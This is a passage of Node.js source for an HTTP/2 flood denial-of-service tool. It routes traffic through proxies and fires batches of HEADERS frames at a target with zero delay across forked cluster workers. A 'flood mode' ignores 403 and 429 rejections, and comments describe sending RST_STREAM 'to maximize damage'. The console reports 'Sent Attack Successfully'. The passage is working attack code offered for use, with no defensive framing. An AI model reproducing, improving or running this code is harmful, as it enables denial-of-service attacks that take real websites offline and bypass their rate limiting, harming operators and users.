                let streamId = 1;
                let data = Buffer.alloc(0);

                let serverMaxStreams = 100;
                let activeStreams = 0;

                let hpack = new HPACK();
                const hpackTableSize = profile.settings.find(s => s[0] === 1)?.[1] || 65536;
                hpack.setTableSize(hpackTableSize);

                // ISP-based settings (from concu2.js)
                const h2Settings = getSettingsForISP(detectedISP, profile.settings);

                // Random window update value (from concu2.js — was fixed)
                const windowUpdateValue = Math.floor(Math.random() * (19963105 - 15663105 + 1)) + 15663105;
                const updateWindow = Buffer.alloc(4);
                updateWindow.writeUInt32BE(windowUpdateValue, 0);

                const frames = [
                    Buffer.from(PREFACE, 'binary'),
                    encodeFrame(0, 4, encodeSettings(h2Settings)),
                    encodeFrame(0, 8, updateWindow) // WINDOW_UPDATE
                ];

                // H2 PING probe (from concu2.js) — probes server immediately
                const pingPayload = crypto.randomBytes(8);
                frames.push(encodeFrame(0, 6, pingPayload, 0));

                // ==================== Pre-build header pool for flood mode ====================
                // Encode 64 different header variants upfront, pick randomly during flood
                // Eliminates per-frame buildHeaders() + hpack.encode() CPU cost
                const HEADER_POOL_SIZE = 64;
                const headerPool = [];
                if (maxFloodMode) {
                    const poolHpack = new HPACK();
                    poolHpack.setTableSize(hpackTableSize);
                    for (let hp = 0; hp < HEADER_POOL_SIZE; hp++) {
                        try {
                            const path = query ? handleQuery(query) : url.pathname;
                            const hdrs = buildHeaders(profile, versionInfo, path);
                            const encoded = poolHpack.encode(hdrs);
                            const weight = Math.random() < 0.5 ? 251 : 231;
                            headerPool.push(Buffer.concat([
                                Buffer.from([0x80, 0, 0, 0, weight]),
                                encoded
                            ]));
                        } catch (e) {
                            // skip this variant
                        }
                    }
                }

                tlsSocket.on('data', (eventData) => {
                    data = Buffer.concat([data, eventData]);

                    while (data.length >= 9) {
                        const frame = decodeFrame(data);
                        if (frame != null) {
                            data = data.subarray(frame.length + 9);

                            // SETTINGS frame
                            if (frame.type == 4 && frame.flags == 0) {
                                if (frame.payload.length >= 6) {
                                    for (let i = 0; i + 6 <= frame.payload.length; i += 6) {
                                        const settingId = frame.payload.readUInt16BE(i);
                                        const settingVal = frame.payload.readUInt32BE(i + 2);
                                        if (settingId === 3) serverMaxStreams = settingVal;
                                    }
                                }
                                tlsSocket.write(encodeFrame(0, 4, "", 1)); // ACK
                            }

                            // HEADERS frame - response
                            if (frame.type == 1) {
                                activeStreams--;
                                if (activeStreams < 0) activeStreams = 0;

                                if (maxFloodMode) {
                                    // FLOOD MODE: skip HPACK decode (saves CPU), NEVER kill connection
                                    // Just count responses and keep hammering regardless of status
                                    if (!statuses["HIT"]) statuses["HIT"] = 0;
                                    statuses["HIT"]++;
                                    // DO NOT disconnect on 403/401/429 — the H2 connection is still valid
                                    // Individual request rejection != connection death
                                } else {
                                    // NORMAL MODE: full decode + smart handling
                                    try {
                                        const decoded = hpack.decode(frame.payload);
                                        const status = decoded.find(x => x[0] == ':status')?.[1];
                                        const retryAfter = decoded.find(x => x[0] == 'retry-after')?.[1];
                                        const cache = decoded.find(x => x[0] == 'cf-cache-status')?.[1];
                                        const idiot = decoded.find(x => x[0] == 'cache-control')?.[1];
                                        const cf = decoded.find(x => x[0] == 'cf-ray')?.[1];

                                        cachecontrol = cache || "DYNAMIC";
                                        iii = idiot || "max-age=0";
                                        cfray = cf || "null";

                                        if (status == "403" || status == "401") {
                                            tlsSocket.end(() => tlsSocket.destroy());
                                            netSocket.end(() => netSocket.destroy());
                                            return;
                                        } else if (status == "429") {
                                            handle429(`${proxyHost}:${proxyPort}`);
                                            if (retryAfter) {
                                                const retryDelay = (parseInt(retryAfter) || 5) * 1000;
                                                if (debugMode) console.log(`[DEBUG] Retry-After: ${retryAfter}s cache: ${cachecontrol} cf-ray: ${cfray}`);
                                                setTimeout(() => {
                                                    tlsSocket.end(() => tlsSocket.destroy());
                                                    netSocket.end(() => netSocket.destroy());
                                                }, Math.min(retryDelay, 30000));
                                            } else {
                                                tlsSocket.end(() => tlsSocket.destroy());
                                                netSocket.end(() => netSocket.destroy());
                                            }
                                            return;
                                        } else if (status) {
                                            if (!statuses[status]) statuses[status] = 0;
                                            statuses[status]++;
                                            trackSuccess(`${proxyHost}:${proxyPort}`);
                                        }
                                    } catch (e) {
                                        hpack = new HPACK();
                                        hpack.setTableSize(hpackTableSize);
                                    }
                                }
                            }

                            // RST_STREAM
                            if (frame.type == 3) {
                                activeStreams--;
                                if (activeStreams < 0) activeStreams = 0;
                            }

                            // GOAWAY
                            if (frame.type == 7) {
                                if (!statuses["GOAWAY"]) statuses["GOAWAY"] = 0;
                                statuses["GOAWAY"]++;
                                if (maxFloodMode) {
                                    // Flood mode: send RST_STREAM before closing to maximize damage
                                    try { tlsSocket.write(encodeRstStream(0, 0)); } catch(e) {}
                                }
                                tlsSocket.end(() => tlsSocket.destroy());
                                netSocket.end(() => netSocket.destroy());
                                return;
                            }

                            // PING frame - reply with PONG (ACK)
                            if (frame.type == 6 && !(frame.flags & 0x1)) {
                                tlsSocket.write(encodeFrame(0, 6, frame.payload, 0x1));
                            }

                            // WINDOW_UPDATE — send back our own to keep flow open
                            if (frame.type == 8 && maxFloodMode) {
                                const wuBuf = Buffer.alloc(4);
                                wuBuf.writeUInt32BE(windowUpdateValue, 0);
                                try { tlsSocket.write(encodeFrame(0, 8, wuBuf)); } catch(e) {}
                            }

                        } else {
                            break;
                        }
                    }
                });

                tlsSocket.on('close', () => {
                    if (debugMode) {
                        if (!statuses["CLOSED"]) statuses["CLOSED"] = 0;
                        statuses["CLOSED"]++;
                    }
                    connectionDied();
                });

                tlsSocket.on('error', () => {
                    tlsSocket.destroy();
                    netSocket.destroy();
                });

                // Send connection preface
                tlsSocket.write(Buffer.concat(frames));

                // ==================== Flood Loop ====================

                const batchSize = maxFloodMode ? 256 : Math.max(64, parseInt(ratelimit));

                function flood() {
                    if (tlsSocket.destroyed) return;

                    // Recycle connection if stream IDs exhausted
                    if (streamId >= 2147483639) {
                        tlsSocket.end(() => tlsSocket.destroy());
                        netSocket.end(() => netSocket.destroy());
                        return;
                    }

                    const batch = [];
                    for (let i = 0; i < batchSize; i++) {
                        let packed;

                        if (maxFloodMode && headerPool.length > 0) {
                            // FLOOD MODE: pick from pre-built pool — zero encoding cost
                            packed = headerPool[Math.floor(Math.random() * headerPool.length)];
                        } else {
                            // NORMAL MODE: generate fresh headers each time
                            const path = query ? handleQuery(query) : url.pathname;
                            const headers = buildHeaders(profile, versionInfo, path);
                            try {
                                packed = hpack.encode(headers);
                            } catch (e) {
                                hpack = new HPACK();
                                hpack.setTableSize(hpackTableSize);
                                packed = hpack.encode(headers);
                            }
                            // Add priority bytes
                            const weight = Math.random() < 0.5 ? 251 : 231;
                            packed = Buffer.concat([
                                Buffer.from([0x80, 0, 0, 0, weight]),
                                packed
                            ]);
                        }

                        const flags = 0x1 | 0x4 | 0x20; // END_STREAM + END_HEADERS + PRIORITY
                        batch.push(encodeFrame(streamId, 1, packed, flags));
                        streamId += 2;
                    }

                    const payload = Buffer.concat(batch);

                    // Backpressure handling
                    const canContinue = tlsSocket.write(payload);

                    if (!canContinue) {
                        // Socket buffer full — wait for drain, with safety timeout
                        let drainFired = false;
                        tlsSocket.once('drain', () => {
                            drainFired = true;
                            if (!tlsSocket.destroyed) flood();
                        });
                        // Safety: if drain never fires within 5s, force continue
                        setTimeout(() => {
                            if (!drainFired && !tlsSocket.destroyed) {
                                flood();
                            }
                        }, 5000);
                    } else {
                        // Socket accepted data — fire again
                        const actualDelay = maxFloodMode ? 0 : delay;
                        if (actualDelay) {
                            setTimeout(flood, actualDelay);
                        } else {
                            setImmediate(flood); // Zero-delay = max CPU
                        }
                    }
                }

                // Start flooding after brief settings exchange window
                setTimeout(flood, 50);

            }).on('error', (err) => {
                tlsSocket.destroy();
                netSocket.destroy();
                connectionDied();
            });
        });
    });

    netSocket.on('error', (err) => {
        connFail++;
        netSocket.destroy();
        connectionDied();
    });

    netSocket.on('timeout', () => {
        connFail++;
        netSocket.destroy();
        connectionDied();
    });

    netSocket.setTimeout(10000);
}

// ==================== Timer ====================

setInterval(() => {
    timer++;
}, 1000);

// ==================== Cluster Management ====================

if (cluster.isMaster) {
    // Detect ISP before forking workers (from concu2.js)
    detectISP().then(() => {
        const workers = {};
        const forkCount = parseInt(threads);

        if (debugMode) {
            console.log(chalk.cyan(`[ISP] Target ISP: ${detectedISP || 'Unknown'}`));
            console.log(chalk.red.bold(`[MODE] ${maxFloodMode ? '--flood' : 'normal'} | ${url.host} | ${forkCount} workers x ${TARGET_CONNECTIONS} conns x batch ${maxFloodMode ? 256 : Math.max(64, parseInt(ratelimit))}`));
        }

        Array.from({ length: forkCount }, (_, i) => cluster.fork({
            core: i % os.cpus().length,
            DETECTED_ISP: detectedISP || ''
        }));
        console.log(`Sent Attack Successfully`);

        cluster.on('exit', (worker) => {
            cluster.fork({
                core: worker.id % os.cpus().length,
                DETECTED_ISP: detectedISP || ''
            });
        });

        cluster.on('message', (worker, message) => {
            workers[worker.id] = [worker, message];
        });

        // RAM monitoring (from concu2.js) — restart workers when RAM > 95%
        const MAX_RAM_PERCENTAGE = 95;
        setInterval(() => {
            const totalRAM = os.totalmem();
            const usedRAM = totalRAM - os.freemem();
            const ramPercentage = (usedRAM / totalRAM) * 100;
            if (ramPercentage >= MAX_RAM_PERCENTAGE) {
                if (debugMode) console.log(chalk.red(`[!] RAM ${ramPercentage.toFixed(1)}% — restarting workers`));
                for (const id in cluster.workers) {
                    cluster.workers[id].kill();
                }
                setTimeout(() => {
                    for (let i = 0; i < forkCount; i++) {
                        cluster.fork({
                            core: i % os.cpus().length,
                            DETECTED_ISP: detectedISP || ''
                        });
                    }
                }, 1000);
            }
        }, 5000);

        if (debugMode) {
            const colorCode = (code) => {
                const red = chalk.red.bold;
                const green = chalk.green.bold;
                const gray = chalk.gray.bold;
                if (code == 200) return green(code);
                if ([403, 502, 503, 504, 520, 522].includes(+code)) return red(code);
                return gray(code);
            };
            var count = 1;
            setInterval(() => {
                let statusesAll = {};
                let totalReqs = 0;
                let totalConnOK = 0;
                let totalConnFail = 0;
                for (let w in workers) {
                    const wData = workers[w];
                    if (!wData) continue;
                    const [wWorker, wMsg] = wData;
                    if (wWorker.state === 'online' && wMsg) {
                        const sq = wMsg.statusesQ || wMsg;
                        if (Array.isArray(sq)) {
                            for (let st of sq) {
                                for (let code in st) {
                                    if (!statusesAll[code]) statusesAll[code] = 0;
                                    statusesAll[code] += st[code];
                                    totalReqs += st[code];
                                }
                            }
                        }
                        totalConnOK += wMsg.connOK || 0;
                        totalConnFail += wMsg.connFail || 0;
                    }
                }
                const statusCodes = Object.keys(statusesAll).length > 0
                    ? Object.entries(statusesAll).map(([code, c]) => `${colorCode(code)}:${c}`).join(' ')
                    : chalk.gray('waiting...');
                const connRate = totalConnOK + totalConnFail > 0
                    ? chalk.green(`${totalConnOK}ok`) + '/' + chalk.red(`${totalConnFail}fail`)
                    : chalk.gray('connecting...');
                const name = chalk.yellow('[FLOOD/TIGER]');
                const timeLeft = chalk.cyanBright(`[${time - count}s]`);
                const ramPct = ((1 - os.freemem() / os.totalmem()) * 100).toFixed(1);
                console.log(`${name} ${timeLeft} | ISP:${chalk.cyan(detectedISP || '?')} | Proxy: ${connRate} | Reqs: [${statusCodes}] | Pool: ${TARGET_CONNECTIONS}/w | RAM: ${ramPct}% | ${target}`);
                count++;
            }, 1000);
        }

        setTimeout(() => process.exit(1), time * 1000);
    });
} else {
    // Receive ISP from master via env
    if (process.env.DETECTED_ISP) detectedISP = process.env.DETECTED_ISP;

    // Worker: spawn connection pool — staggered ramp up to avoid proxy overload
    const RAMP_DURATION = maxFloodMode ? 3000 : 1000; // spread spawns over this many ms
    for (let i = 0; i < TARGET_CONNECTIONS; i++) {
        setTimeout(() => {
            spawnConnection();
        }, Math.floor(Math.random() * RAMP_DURATION));
    }

    // Always send stats (from lonto.js — was debug-only)
    setInterval(() => {
        if (statusesQ.length >= 4) statusesQ.shift();
        statusesQ.push(statuses);
        statuses = {};
        process.send({ statusesQ, connOK, connFail });
        connOK = 0;
        connFail = 0;
    }, 250);

    setTimeout(() => process.exit(1), time * 1000);
}
